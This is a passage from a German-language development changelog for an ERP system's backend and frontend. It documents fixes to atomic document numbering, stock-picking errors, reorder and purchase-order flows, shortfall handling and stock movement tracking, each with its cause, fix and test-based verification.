  `count(docs) + 1`, `_next_count_max_by_regex` als `max(Nummer) + 1`. Beim
  Zählen wiederholt sich die Nummer nach **jeder** Löschung, beim Maximum,
  sobald der höchste Beleg gelöscht wird. Dazu kam eine Race Condition: zwei
  gleichzeitige Anfragen lesen denselben Stand und bekommen dieselbe Nummer.
- **Fix:** Zählerstand liegt persistent in der neuen Collection
  `number_counters` (ein Dokument je Belegart und Jahr, Schlüssel z. B.
  `sales_quote:2026`) und wird per **atomarem `$inc`** in `_next_counter`
  hochgezählt. Unique-Index auf `key` (`server.py`), damit zwei gleichzeitige
  **Erst**zugriffe nicht beide einen Zähler anlegen — der Verlierer zieht
  regulär hoch (`DuplicateKeyError`-Zweig).
- **Erstbefüllung:** Fehlt der Zähler, richtet ihn `_max_suffix` am höchsten
  vorhandenen Beleg aus. Ein bestehendes System beginnt nach dem Update also
  **nicht** wieder bei 1. Die Seed-Funktion läuft genau einmal je Zähler.
- **Bewusste Folge:** Löschen hinterlässt eine **Lücke** in der Reihe. Das ist
  die richtige Seite des Kompromisses — eine erklärbare Lücke ist harmlos, eine
  doppelte Belegnummer nicht.
- **Umgestellt wurden alle Generatoren** (Verkaufsanfrage, Angebot, AB,
  Einkaufsanfrage, Bestellung, Einkaufsangebot, Projekt, Aus-/Eingangsrechnung,
  Gutschrift, Storno, Mahnung, Wareneingang, Kunde, Interessent, Lieferant,
  Shipment, Packliste). `_next_count_by_regex` und `_next_count_max_by_regex`
  sind ersatzlos entfallen; der gemeinsame Weg ist `_next_for(key, collection,
  field)`. `generate_variant_article_number` bleibt unberührt — die
  7-stellige Artikelnummer ist bewusst zufällig, nicht fortlaufend.
- **Zwei Details:**
  - Die Regex `^PREFIX-JJJJ-\d+$` schließt **Unternummern** wie
    `BEST-2026-00001-2` (ein Auftrag je Lieferant) aus; sie entstehen im
    Aufrufer aus der Basisnummer und ziehen keinen eigenen Zähler.
  - Der Zählerschlüssel enthält **kein Präfix**: wird es in den Geschäftsregeln
    geändert, läuft die Reihe weiter, statt bei 1 neu zu beginnen und damit alte
    Nummern zu spiegeln.
  - `generate_receipt_number` zählte vorher **alle** Wareneingänge unabhängig
    vom Jahr, formatierte die Nummer aber mit Jahr. Jetzt ist der Zähler
    jahresbezogen wie das Format.
- **Betroffene Dateien:** `backend/routes/helpers/numbering.py`,
  `backend/server.py`, `CLAUDE.md` (§5.3, §6).
- **Verifikation** (gegen die frisch zurückgesetzte DB):
  - Drei Anfragen anlegen → `EA-2026-00001/02/03`, die mittlere **und** die
    letzte löschen, zwei neue → `00004/00005`; **keine** Wiederholung. Nach dem
    Löschen *aller* Anfragen folgt `00006`, nicht wieder `00001`.
  - Erstbefüllung: Zähler von Hand entfernt (simuliert ein gerade
    aktualisiertes System) → nächste Nummer setzt am Bestand an (`00007` →
    `00008`), nicht bei 1.
  - Nebenläufigkeit: 10 gleichzeitige Anlagen → 10 **verschiedene** Nummern.
  - Rundlauf über weitere Belegarten: Kunde `K-00006/07`, Lieferant
    `L-00006/07`, Angebot `ANG-2026-00028/29`, Projekt `PRJ-2026-00028/29`,
    AB `AB-2026-00006/07` — je eindeutig; nach dem Löschen der Kunden folgt
    `K-00008`.
  - 129 Backend-Tests grün. Alle Testdaten wieder entfernt (Belege bei 0,
    Kunden 5 + Lager-Kunde).
- **Vorbestehend rot:** `test_conversion_check.py` (3×) hängt an fest
  verdrahteten Dokument-IDs, die es nach dem DB-Reset nicht mehr gibt —
  per `GET` gegengeprüft: alle drei liefern 404.
- **Testhygiene nachgeschärft:** `test_stock_quote_flow.py` räumte seine
  Lagerpositionen über `GET /internal-warehouse-stock` weg — dort fehlen aber
  **aufgebrauchte** Positionen (Status `versendet`), weil sie Historie und kein
  Bestand sind (§5.5a). Nach jedem Lauf blieben deshalb 0-Mengen-Leichen liegen.
  Aufgeräumt wird jetzt über `GET /packing-items`, gefiltert auf die eigenen
  Testartikel. Gegenprobe: nach einem vollen Lauf 0 Rückstände.
- **Bekannt und unverändert:** `test_dunning_mahnwesen.py` und
  `test_datev_export.py` legen Rechnungen und Mahnvorgänge an und räumen
  **nicht** auf (für Mahnvorgänge gibt es nicht einmal einen DELETE-Endpunkt).
  Nach einem Lauf bleiben Belege liegen und müssen von Hand entfernt werden.

### Auslagern schlug mit 500 fehl, nachdem der Bestand entnommen war – FIX 2026-08-17
- **Gemeldet:** „Lagerware auslagern" endet in einer Fehlermeldung, obwohl die
  Bestandszahl sinkt. Im Network-Reiter: `pick-stock` → **500**.
- **Ursache:** `routes/sales.py::pick_confirmation_stock` schrieb den
  Entnahme-Vermerk über `item.setdefault("stock_picks", []).append(...)`.
  `setdefault` setzt den Standard nur, wenn der Schlüssel **fehlt** — hier
  existiert er mit dem Wert `None`, und `None.append(...)` wirft
  `AttributeError`. Ergebnis: HTTP 500 **nach** der bereits erfolgten Entnahme.
- **Warum `None` und nicht „fehlt":** `stock_picks` ist im Modell
  `Optional[...] = None`. Die Freigabe im UI lädt das Angebot über
  `GET /sales-quotes/{id}` (`response_model=SalesQuote` füllt **alle**
  Modellfelder aus) und speichert es komplett zurück — ab da steht der
  Schlüssel mit `None` im Beleg und wandert so in die AB.
- **Warum die Tests es nicht fanden:** `_approve` schickte nur
  `{"status": "approved"}`. Dabei bleibt der Schlüssel abwesend und
  `setdefault` funktionierte. Der Fehler hing also an einem Weg, den nur die
  Oberfläche geht.
- **Fix:** `item["stock_picks"] = (item.get("stock_picks") or []) + [{…}]`.
- **Folgeschaden beim Nutzer:** Jeder fehlgeschlagene Versuch hatte den Bestand
  bereits entnommen und eine Pickliste-Position angelegt; der Vermerk an der AB
  (`picked_quantity`, `stock_picks`) und die Beleg-Verknüpfung am Packing-Item
  (`confirmation_number`) werden erst **nach** der Absturzstelle geschrieben.
  Zurück blieben verwaiste Positionen ohne AB-Bezug, während die AB weiterhin
  „nichts ausgelagert" anzeigte — mehrfaches Klicken vervielfachte das.
- **Lehre für die Reihenfolge:** Die Verknüpfung am Packing-Item sollte
  unmittelbar nach `perform_lager_pick` geschrieben werden, nicht nach der
  Buchführung am Beleg — dann hinterlässt ein späterer Fehler wenigstens keine
  unzuordenbare Position. (Nicht umgesetzt, hier notiert.)
- **Verifikation:** Neuer Regressionstest
  `test_auslagern_nach_freigabe_ueber_das_ganze_dokument` geht exakt den
  UI-Weg (Angebot laden, vollständig zurückspeichern, konvertieren) und prüft
  vorab, dass `stock_picks` als `None` vorliegt. Mit `git stash` gegengeprüft:
  **ohne** den Fix schlägt er mit 500 fehl, **mit** Fix grün. Insgesamt 32
  Tests grün.
- **Nebenbei:** Der `catch` im Frontend zeigte nur „Auslagern fehlgeschlagen".
  Er unterscheidet jetzt fachliche Ablehnung (`detail`), Serverfehler
  (Status + Statustext) und ausbleibende Antwort — und loggt den Fehler in die
  Browser-Konsole. Ohne das wäre der 500 weiter unsichtbar geblieben.

### Auslagern: Grenze der bestellten Menge abgesichert – 2026-08-17
- **Anlass:** Nach dem 500-Fehler oben war unklar, ob die Bestellmenge
  überhaupt eine harte Grenze ist — im Bestand lagen 10.000 Stk. bei einer AB
  über 2.000, und fünf Fehlversuche hatten 10.000 entnommen.
- **Serverseitig galt die Grenze schon** (`quantity > open_qty` → Ablehnung,
  `open_quantity = quantity − picked_quantity`); sie war nur wirkungslos, weil
  `picked_quantity` durch den Absturz nie gespeichert wurde.
- **Jetzt zusätzlich im Eingabefeld:** `setQty` begrenzt die Eingabe auf die
  offene Menge — eine Eingabe anzubieten, die sicher scheitert, ist keine
  Bedienung. Die **Bestands**grenze bleibt bewusst offen („warnen, nicht
  blockieren"): der Server entnimmt, was da ist, und meldet den Rest.
- **Zwei neue Tests** halten die Grenze fest:
  `test_vollstaendig_ausgelagert_laesst_keine_weitere_entnahme_zu` (Position
  voll entnommen, Lager noch voll → weitere Entnahme abgelehnt, Bestand
  unangetastet) und `test_summe_mehrerer_entnahmen_bleibt_bei_der_bestellmenge`
  (1000 + 2000 + 1000 = 4000 gehen durch, ein weiteres Stück nicht).
- **Datenkorrektur beim Nutzer (Testdaten):** Die 8 verwaisten Positionen
  (25.000 Stk., ohne AB-Bezug) wurden gelöscht und die Menge über die reguläre
  Zugangsbuchung ins Lager zurückgebucht — mit Notiz „Rücknahme
  fehlgeschlagener Auslagerungen". Bestand danach 45.000, beide ABs wieder bei
  0 ausgelagert. Das Aufräumskript prüfte vorher die erwartete Konstellation
  (genau 8 Positionen, genau 25.000) und hätte sonst abgebrochen.

### Auslagern: Beleg-Bezug zuerst, Buchung je Entnahme – 2026-08-17
- **Anlass:** Nachtrag zum 500-Fehler. Dort blieb die Position ohne AB-Bezug
  liegen, weil die Verknüpfung am Packing-Item erst **nach** der Buchführung am
  Beleg geschrieben wurde und der Absturz dazwischen lag.
- **Umgestellt in `pick_confirmation_stock`:**
  1. `perform_lager_pick` (ab hier ist der Bestand entnommen),
  2. **sofort** `order_confirmation_id`/`confirmation_number`/`quote_id`/
     `position_number` am neuen Packing-Item,
  3. dann `picked_quantity`/`stock_picks` — und zwar **je Entnahme** über einen
     positional update (`items.$`) statt gesammelt am Ende über die ganze
     `items`-Liste.
- **Wirkung:** Was nach der Entnahme noch schiefgeht, macht die Position nicht
  mehr unauffindbar; und der Fehlschlag einer späteren Position kostet nicht
  mehr die Buchung der bereits erledigten.
- **Ehrlich zur Testlage:** Beide neuen Tests
  (`test_entnommene_position_traegt_sofort_den_belegbezug`,
  `test_fehlschlag_reisst_die_buchung_der_vorherigen_position_nicht_mit`) laufen
  **auch mit der alten Reihenfolge grün** — mit `git stash` gegengeprüft. Im
  Erfolgsfall schrieb der gesammelte Update am Ende dasselbe, und eine
  fachliche Ablehnung wird ohnehin abgefangen. Sie sichern also die
  Zusicherungen, **nicht** den Umbau; der verkleinert nur das Fenster für
  unerwartete Fehler und ist über die API nicht beobachtbar. Ein Test dafür
  bräuchte eine eingeschleuste Störung — dieses Repo testet aber
  ausschließlich über HTTP gegen die laufende API.
- **Verifikation:** 98 Tests grün (Lager-, Angebots- und Split-Suiten).

### Auslager-Knopf sperrt sich, wenn nichts mehr offen ist – 2026-08-17
- **Vorschlag des Nutzers:** Ist alles ausgelagert, soll der Knopf auf der AB
  nicht mehr klickbar sein, mit Tooltip.
- **Umgesetzt, aber nicht nur gesperrt:** Der Dialog war bis dahin die einzige
  Stelle, an der die bereits ausgelagerte Menge ablesbar war. Ein stumm
  gesperrter Knopf hätte diese Auskunft ersatzlos genommen. Der Zustand steht
  deshalb im Knopf selbst — Beschriftung wechselt auf „Lagerware ausgelagert",
  Tooltip nennt die Menge („Bereits vollständig ausgelagert (2.000 Stk.)")
  bzw. den Rest („Noch 5.000 Stk. auszulagern").
- **Fallstrick:** Ein `disabled`-Button feuert in den meisten Browsern **keine**
  Hover-Events — `title` und der vorhandene `group-hover`-Tooltip wären daran
  unsichtbar geblieben. Beides hängt deshalb am umschließenden `<span>`.
- **Berechnung:** `stockOpen = Σ max(0, quantity − picked_quantity)` über die
  Positionen mit `is_stock_item`. `max(0, …)` fängt eine (theoretische)
  Überentnahme ab, `|| 0` das `picked_quantity: null` aus dem Modell — derselbe
  Optional-Wert, der beim Auslagern schon einmal einen 500 ausgelöst hat.
- **Verifikation:** Zustandsberechnung gegen die echten Belege geprüft
  (AB-2026-00036 gesperrt bei 2.000 ausgelagert, AB-2026-00023 aktiv bei 5.000
  offen) und gegen sieben Randfälle (null, Teilmenge, Überentnahme, mehrere
  Positionen, AB ohne Lagerware, leerer Beleg). Build grün, Undef-Check
  0 Fehler.

### Nachbestellen erzeugt direkt eine Bestellung – 2026-08-17
- **Gemeldet:** „Ich muss erst ein Angebot daraus machen, bevor ich bestellen
  kann. Ein Angebot brauche ich aber nicht, wenn ich fürs Lager bestelle."
- **Der Einwand stimmt:** Ein Angebot ist eine Zusage an einen **Kunden**. Bei
  einer Nachbestellung ans eigene Lager gibt es keinen Kunden — der Umweg
  Einkaufsanfrage → Angebot → Bestellung ist fachlich sinnlos.
- **Umgesetzt: verzweigen statt ersetzen.** Die beiden Wege beantworten
  verschiedene Fragen. Steht am Lagerartikel ein **Lieferant**, ist „bei wem
  und zu welchem Preis" beantwortet → direkt eine **Bestellung** (Entwurf).
  Fehlt er → Einkaufsanfrage wie bisher, um überhaupt einen zu finden. Der
  Knopf heißt entsprechend „Nachbestellen" bzw. „Preise anfragen", damit er
  nicht überrascht.
- **Kein neuer Endpunkt nötig:** `POST /purchase-orders/quick-create` gab es
  schon für die Schnellanlage aus dem Produktionsplan und passt exakt.
  - **`status_target: "draft"` ist Pflicht** — bei `"ordered"` legt der Endpunkt
    zusätzlich eine Auftragsbestätigung an; eine AB an das eigene Lager ergibt
    keinen Sinn.
  - **Kein `create_sales_quote`** — der Wareneingang liest das Angebot nur
    optional (Wunsch-KW aus dem Laufzettel), eine Kundenrechnung gibt es nicht.
    Vorher geprüft: ohne Angebot bleibt das Feld leer, die Ware landet trotzdem
    im Lagerbestand.
  - Die Position trägt `is_stock_item` + `variant_id`, damit
    `_auto_link_articles` sie überspringt — sonst entstünde über einen
    unvollständigen Fingerprint eine Geistervariante.
- **Dialog** `stock/StockReorderModal.jsx` fragt Menge und Liefer-KW.
  Vorbelegt: Fehlmenge zum Mindestbestand (leer, wenn der Bestand darüber
  liegt — eine geratene Zahl wäre schlechter als keine) und KW + 2. Fehlt der
  EK am Lagerartikel, warnt der Dialog, dass die Bestellung mit Preis 0
  entsteht.
- **Nebenaufräumung:** `getCurrentIsoWeek`/`mondayOfIsoWeek` lagen kopiert in
  `LagerPickModal` (und sinngemäß in `PacklistTab`) — sie stehen jetzt in
  `frontend/src/utils/isoWeek.js`, `LagerPickModal` importiert von dort.
- **Verifikation:** Durchlauf gegen die echte API mit 12 Zusicherungen —
  Empfänger ist der Lager-Kunde, Lieferant gesetzt, Status `draft`, **kein**
  Schatten-Angebot, Liefertermin übernommen, Menge und EK korrekt,
  Positionswert EK-basiert, Spezifikation am Beleg, Variante unverändert
  verknüpft, **keine** Geistervariante, **keine** Auftragsbestätigung erzeugt;
  Vorschlagsmenge = Mindestbestand − Bestand. Testdaten entfernt. Frontend
  „Compiled successfully", Undef-Check 0 Fehler, 35 Backend-Tests grün.

### Bestellung aus „Nachbestellen" ließ sich nicht speichern (422) – FIX 2026-08-17
- **Gemeldet:** Bestellung über „Nachbestellen" angelegt, beim Bearbeiten
  **422 Unprocessable Entity**.
- **Ursache, vorbestehend in `quick_create_purchase_order`:** Der Endpunkt setzt
  `total_price`, aber **nie `unit_price`**. `PurchaseOrder.items` ist
  `List[QuoteItem]`, und dort ist `unit_price: float` ein **Pflichtfeld**. Der
  PUT scheiterte deshalb mit `items.0.unit_price: Field required`. Das betrifft
  **jede** über `quick-create` angelegte Bestellung — auch die Schnellanlage aus
  dem **Produktionsplan**, nicht nur die Nachbestellung. Der Fehler lag seit
  Einführung von `quick-create` dort; die Nachbestellung hat ihn nur sichtbar
  gemacht.
- **Fix:** `unit_price = sales_price_per_1000 / 1000` (VK je Stück, wie in
  `build_quote_item`), dazu `price_per_1000` gefüllt. `total_price` bleibt
  EK-basiert — dieselbe Aufteilung, die `convert-to-purchase-order` erzeugt.
- **Bestandsdaten repariert:** Die eine betroffene Bestellung (BEST-2026-00038)
  hat `unit_price` nachgetragen bekommen (0,017 aus VK 17,00/1.000); danach
  liefert der PUT 200. Das Reparaturskript setzt den Wert nur, wo er fehlt.
- **Verifikation:** Neuer Test
  `test_nachbestellung_erzeugt_eine_speicherbare_bestellung` legt über
  `quick-create` an, prüft `unit_price`/`total_price` und **speichert die
  Bestellung unverändert zurück**. Mit `git stash` gegengeprüft: ohne den Fix
  schlägt er fehl („unit_price fehlt"). 102 Tests grün.
- **Vorbestehend rot:** `test_combine_purchase_orders.py` (4×) erwartet
  `BEST-2026-00002`/`00004` und mindestens eine kombinierte Bestellung — nach
  dem DB-Reset existiert genau **eine** Bestellung und keine kombinierte.

### Einkaufsanfrage fürs Lager direkt bestellbar – 2026-08-17
- **Gemeldet:** Nach „Preise anfragen" gab es aus der Einkaufsanfrage nur den
  Weg über ein Angebot — dieselbe Lücke wie beim Nachbestellen, eine Stufe
  später. Aus einer EA führte bis dahin **ausschließlich**
  `convert-to-quote`.
- **Neu:** `POST /purchase-inquiries/{id}/convert-to-order`. Bewusst **auf den
  Lager-Kunden beschränkt**: Bei einer Kundenanfrage soll der Kunde freigeben,
  was bestellt wird — dort bleibt das Angebot der richtige Weg, und der Endpunkt
  lehnt mit 400 und Begründung ab. Nur beim eigenen Lager gibt es niemanden,
  dem man etwas anbietet.
- **Verhalten wie `convert-to-purchase-order`:** je Lieferant eine Bestellung
  (Unternummern `-1`, `-2`, … mit `parent_order_number`), Status `draft`,
  Positionswert EK-basiert. Zusätzlich: `purchase_inquiry_id` und
  `inquiry_number` am Beleg als Herkunft, `sales_quote_id` bleibt leer. Die
  Anfrage wechselt auf `status: "ordered"`.
- **`unit_price` von Anfang an gesetzt** — die Lehre aus dem quick-create-Fehler
  vom selben Tag: ohne diesen Wert wäre die Bestellung nicht speicherbar
  gewesen.
- **Positionen ohne Lieferant** werden abgelehnt (mit Nennung der
  Positionsnummern); das Frontend prüft das zusätzlich vorab, damit man den
  Fehler früher sieht.
- **UI:** Der Eintrag „Bestellung — Direkt beim Lieferanten bestellen" steht im
  vorhandenen „Weiterschicken"-Menü der EA-Detailseite, **über** dem
  Verkaufsangebot und nur bei Lager-Anfragen. Erkennung über
  `GET /customers/internal-warehouse`.
- **Verifikation:** 13 Zusicherungen gegen die echte API — zwei Lieferanten
  ergeben zwei Bestellungen, Empfänger Lager, Entwurf, kein Angebot verknüpft,
  Herkunft vermerkt, `unit_price` gesetzt, Positionswert EK-basiert, Bestellung
  **speicherbar**, Anfrage auf `ordered`; Kundenanfrage → 400 mit Verweis aufs
  Angebot; Anfrage ohne Lieferant → 400. Testdaten entfernt. 99 Tests grün,
  Frontend „Compiled successfully".

### Lagerware in gemischten Angeboten: AB-Lücke und Fehlmenge – 2026-08-18
- **Gemeldet:** Angebot mit Produktions- **und** Lagerware. In Bestellung und
  Produktionsplan fehlt die Lagerware zu Recht — in der **Auftragsbestätigung**
  aber auch, und damit die Schaltfläche „Lagerware auslagern".
- **Ursache:** Die AB entsteht auf dem UI-Weg **nicht** aus dem Angebot, sondern
  automatisch aus der **Bestellung** (`PUT /purchase-orders/{id}` mit
  `status: "ordered"`); ihre Positionen kommen aus `resolve_confirmation_items`
  über die Bestellpositionen. Da `convert-to-purchase-order` die Lagerware
  entfernt, fehlte sie auch in der AB. Reproduziert.
- **Zweites, gravierenderes Loch (dabei gefunden):** Die Lagerware wurde
  **immer** übersprungen, unabhängig vom Bestand. Bei 10.000 verkauft und 3.000
  im Lager fielen 7.000 still unter den Tisch — der Kunde hätte weniger
  bekommen, als er gekauft hat.

**Umgesetzt (nach Rücksprache):**
- **Fehlmenge wird mitbestellt.** `convert-to-purchase-order` rechnet je
  Lagerware-Position `Fehlmenge = verkauft − freier Bestand` und legt nur diesen
  Rest als Bestellposition an — mit **derselben Positionsnummer** wie im
  Angebot. Ein Bestand bedient dabei mehrere Positionen derselben Ware nur
  einmal (`rest_stock`). Fehlt der Position ein Lieferant, kommt er aus dem
  Lagerartikel-Stammsatz. Die Antwort meldet je Position `from_stock` und
  `shortfall`.
- **AB wieder vollständig.** `resolve_confirmation_items` ersetzt eine
  Bestellposition ohnehin durch die Angebotsposition gleicher Nummer — die
  Fehlmengen-Position wird dadurch automatisch wieder zur **vollen** verkauften
  Menge. Voll gedeckte Lagerware hat gar keine Bestellposition und wird jetzt
  aus dem Angebot **nachgetragen**, aber nur einmal je Angebot: bei mehreren
  Lieferanten entsteht je Bestellung eine AB, und die Lagerware darf nicht in
  jeder auftauchen.
- **Neu: „Vorab-Lieferung" je Angebotsposition** (`advance_delivery`,
  Checkbox an der Lagerware-Position). Gesetzt: die verfügbare Menge geht sofort
  raus, der Rest kommt über die Bestellung nach. Nicht gesetzt: die Position
  wartet, bis sie **vollständig lieferbar** ist.
  - **Korrektur während der Umsetzung:** Die Regel hing zuerst an der
    *eingegebenen* Menge (`quantity < open_qty`) und blockierte damit auch das
    Aufteilen bei **ausreichendem** Bestand — zwei bestehende Tests fielen zu
    Recht darüber. Sie hängt jetzt an der **Verfügbarkeit**: deckt der Bestand
    die offene Menge, ist ein Aufteilen in mehrere Fuhren eine reine
    Logistikfrage und bleibt erlaubt.
  - `test_unterdeckung_entnimmt_anteilig_statt_abzubrechen` setzt jetzt
    `advance_delivery` — die anteilige Entnahme ist genau das, was der Haken
    freischaltet.
- `is_stock_shortfall` markiert die Fehlmengen-Position in der Bestellung.
  `advance_delivery` ist wie `is_stock_item` `Optional[bool]` und wird in
  `build_quote_item` über `bool(...)` gesetzt (sonst 422 bei jedem Angebot).
- **Verifikation:** Drei Szenarien end-to-end mit 16 Zusicherungen — (A) Bestand
  3.000 / verkauft 10.000 **mit** Vorab: 7.000 mitbestellt, AB zeigt 10.000,
  Teilmenge darf raus; (B) dasselbe **ohne** Vorab: Fehlmenge trotzdem bestellt,
  Teilentnahme abgelehnt; (C) Bestand deckt alles: nichts bestellt, Lagerware
  trotzdem in der AB und vollständig auslagerbar. Dazu vier neue pytest-Fälle;
  103 Tests grün, Frontend „Compiled successfully".

### Freigegebene Menge, Positionsnummern und Artikelnummer – FIX 2026-08-18
Gemeldet an Vorgang PRJ-2026-00355 (Angebot mit Lagerware + Produktionsware).

- **Freigegebene Menge wurde ignoriert.** Die Freigabe legt die gewählte
  Staffelmenge in `selected_quantity`; `quantity` bleibt die angebotene
  Basismenge. `convert-to-purchase-order` übernahm die Auswahl aber **nur im
  Varianten-Zweig** (`if variants and selected_qty`). Beide Positionen des
  Vorgangs hatten **null Varianten** — also gingen 10.000/20.000 in Bestellung,
  Produktionsplan und AB statt der freigegebenen 20.000/30.000.
  - **Fix:** Neue Funktion `utils/pricing.effective_quantity(item)` als einzige
    Wahrheit („`selected_quantity`, sonst `quantity`"). `calculate_item_total`
    rechnete schon immer so; jetzt ziehen `convert-to-purchase-order`,
    `convert-to-confirmation`, `resolve_confirmation_items` und die
    Lagerdeckung ihre Menge ebenfalls dort.
  - **Produkt-Spezifikationen sind nicht betroffen** (ausdrücklich geprüft):
    die `selected_material`/`selected_print_*`-Übernahme steht **vor** dem
    Varianten-Zweig und läuft immer. Im gemeldeten Vorgang waren ohnehin alle
    `selected_*` leer.
- **Transportrechner zeigte 3 statt 8 Kombinationen.** `useTransportCalculator`
  bildete seine „virtuellen Positionen" nur aus **Varianten**; ohne Varianten
  blieb je Position genau eine Menge übrig. Jetzt kommen die Mengen ersatzweise
  aus den **Staffelmengen** — bei 2 Positionen mit je 2 Staffelmengen also 4
  Einzel- + 4 Paar-Kombinationen = 8. Der Wert je Menge kommt aus `price_per_1000`;
  nur bei einer einzigen Menge gilt weiter der gespeicherte Positionswert.
- **Bestellung begann bei „Position 2".** Wird Lagerware vom Bestand gedeckt,
  fehlt ihre Position — die Nummerierung blieb aber die des Angebots. Die
  Bestellung nummeriert jetzt fortlaufend ab 1 und merkt sich die
  Angebotsnummer in `quote_position_number`; die AB löst darüber ihre
  Angebotsposition auf (vorher über `position_number`). Positionen werden vor
  dem Nummerieren nach Angebotsreihenfolge sortiert, damit angehängte
  Fehlmengen nicht ans Ende rutschen.
- **Artikelnummer fehlte auf Angebot und Bestellung.** `_render_position_row`
  gab nur Produktname und Spezifikation aus. Die `variant_number` steht jetzt
  als eigene Zeile unter dem Produktnamen — in Angebot, Auftragsbestätigung und
  Bestellung (dieselbe Funktion bedient alle drei).
- **Fehler beim Umbau gefunden und behoben:** Der Nachtrag der Lagerware in die
  AB verglich gegen die **neu vergebene** Positionsnummer der Bestellung und
  hielt die Position dadurch für schon vorhanden — die Lagerware fehlte weiter.
  Verglichen wird jetzt über die Angebotsposition
  (`abgedeckte_angebotspositionen`, `quote_position_number`). Die AB
  nummeriert am Ende ebenfalls fortlaufend, sonst könnten aufgelöste und
  nachgetragene Position dieselbe Nummer tragen.
- **Verifikation:** Durchlauf über die ganze Kette mit 15 Zusicherungen —
  Freigabe 20.000/30.000 kommt in Bestellung, AB und Auslager-Dialog an;
  Bestellung beginnt bei Position 1 und vermerkt die Angebotsposition; AB trägt
  beide Positionen mit eindeutigen Nummern; Lagerware vollständig auslagerbar;
  Artikelnummer im Angebots-PDF. Separat für Angebots- **und** Bestell-PDF mit
  Textextraktion geprüft (die erste Fassung suchte in den komprimierten
  Rohbytes und war untauglich). 111 Backend-Tests grün, Frontend „Compiled
  successfully".
- **Noch offen:** Warum die beiden Positionen des Vorgangs gar keine Varianten
  hatten, ist ungeklärt — bei zwei Staffelmengen erzeugt das Formular
  normalerweise welche. Die Kette ist jetzt aber unabhängig davon korrekt.

### Artikelnummer im UI, Lagerware-Badge, Auslager-Dialog und Lager-Bewegungen – 2026-08-18
Fünf Meldungen aus dem Betrieb, alle rund um die Lagerware.

- **Artikelnummer fehlte in den Detailseiten.** Der Vortag hatte sie nur in die
  PDFs gebracht (`pdf_service._render_position_row`). Sie steht jetzt auch im
  UI unter dem Positionstitel — `QuoteItemCard` bedient damit Angebot **und**
  Auftragsbestätigung, `OrderItemCard` die Bestellung. Der Kopf ist dafür von
  einer `<h3>` auf einen Block mit Titelzeile + Unterzeile umgestellt.
- **Lagerware war in der Position nicht erkennbar.** Neues Badge „Lagerware"
  (grün, Warehouse-Icon) an Angebots- und AB-Positionen mit `is_stock_item`;
  in der Bestellung markiert „Fehlmenge Lagerware" die `is_stock_shortfall`-
  Position. Ohne das sah eine Lagerware-Position aus wie jede andere, obwohl
  sie einen völlig anderen Weg nimmt (keine Bestellung, Entnahme über die AB).
- **Artikelnummer wurde beim Wählen einer Lagerware nicht ins Formular
  übernommen.** `applyStockArticle` setzte nur `articleSearchTerms`; die
  Nummer stand zwar in `position.variant_number`, das Feld „Artikel" ist aber
  eigener State (`variantSearchTerms`) und blieb leer — es sah aus, als sei
  kein Artikel gewählt. Gefixt an allen drei Stellen: Picker, Deep-Link
  (`loadStockArticlePosition`) und **Duplizieren** (`loadTemplateQuote`, hatte
  denselben Fehler). Die Auflösung liegt jetzt einmalig in `stockVariantNumber`.
- **„Vorab-Lieferung" wurde als Automatik missverstanden.** Der Haken ist eine
  reine *Erlaubnis*: gesetzt darf `pick-stock` eine Teilmenge entnehmen, sonst
  wartet die Position auf vollständige Lieferbarkeit. Auf die Bestellung wirkt
  er nicht (die Fehlmenge geht so oder so mit). Gebucht wurde bisher erst, wenn
  jemand auf der AB den Knopf fand.
  - **Neu:** Enthält das Angebot Lagerware, navigiert die Umwandlung auf
    `/sales/order-confirmations/<id>?auslagern=1` und die AB öffnet den
    Auslager-Dialog von selbst — mit den bereits vorbelegten Mengen (voll
    gedeckt bzw. verfügbare Teilmenge bei Vorab-Lieferung).
  - **Bewusst keine automatische Buchung:** eine Entnahme ist eine
    Bestandsbewegung und nur über „Menge korrigieren" wieder geradezuziehen.
    Ein Klick, aber ein bewusster. Das Flag wird sofort per `replace` aus der
    URL genommen, sonst käme der Dialog bei jedem Reload wieder.
- **Lagerbestand zeigt jetzt Bewegungen statt nur Bestände.** Der Block
  „Eingelagerte Positionen" listete die offenen Lose mit ihrer *aktuellen*
  Menge. Man sah nicht, was dazugekommen und was rausgegangen ist — schlimmer:
  **`perform_lager_pick` hinterließ an der Quellposition gar keine Spur.** Die
  Menge sank still, die Notiz landete am neuen Item beim Zielkunden und damit
  außerhalb des Lagerbestands.
  - Abgänge und Korrekturen stehen jetzt als `stock_movements` (vorzeichen-
    behaftet) an der Lagerposition — `stock_movement()` ist das Format,
    geschrieben von `perform_lager_pick` (`out`, auch bei geplanter Entnahme:
    „Reserviert für …") und `correct_stock_quantity` (`correction`, Differenz).
  - **Der Zugang wird nicht mitgeschrieben, sondern zurückgerechnet**
    (`_build_stock_movements`): heutige Menge minus aller seither gebuchten
    Veränderungen. Dadurch erscheint *jeder* Weg ins Lager — Bestellung,
    Restposten-Split, manuelle Zugangsbuchung — ohne dass die erzeugende Stelle
    davon wissen muss. Für Lose, die **vor** dieser Änderung entnommen wurden,
    fehlt der Abgang; ihr Zugang erscheint in Höhe des Restbestands.
  - **Die Bewegungsabfrage geht über *alle* Positionen des Lager-Kunden**, auch
    die auf `versendet` gefallenen. Die Bestands-Aggregation blendet die aus
    (§5.5a) — dort verschwände ausgerechnet die Entnahme, die ein Los
    aufgebraucht hat. Reservierte Positionen bleiben außen vor: sie sind kein
    eigener Zugang, ihr Abgang steht am Quell-Los.
  - Antwort rein additiv erweitert: `movements` + `movement_count` je Zeile,
    auch an den leeren Lagerwaren-Zeilen (gerade dort steht, wohin der letzte
    Bestand ging). `positions` bleibt unverändert im Vertrag.
  - Frontend `StockGroupDetails`: Zugang grün „+ 5.000 Stk.", Abgang rot
    „− 2.000 Stk.", Korrektur neutral grau mit Vorzeichen. „Menge korrigieren"
    und „Löschen" hängen an der **Zugangszeile** — sie ist 1:1 die eingelagerte
    Position — und nur, solange das Los noch im Lager liegt (`offen`).
- **Verifikation:** Vier neue pytest-Fälle in `test_lager_pick.py` (Abgang
  sichtbar und Zugang bleibt die Ursprungsmenge; leergelaufenes Los behält
  seine Bewegungen; Korrektur vorzeichenbehaftet; geplante Entnahme als
  Reservierung). 21 Tests in `test_lager_pick.py`, 71 in den übrigen
  Lager-/Lagerware-Suiten grün, Frontend „Compiled successfully", undef-Check
  ohne neue Befunde.

### Sortierbare Übersichten, „Bestellt"-Knopf, FIFO-Reihenfolge, freigegebene Menge – 2026-08-19

Sechs gemeldete Punkte aus dem Tagesbetrieb.

**1) Übersichten lassen sich nach Spalten sortieren.** Verkauf (Anfragen,
Angebote, Auftragsbestätigungen) und Einkauf (Anfragen, Bestellungen) hatten
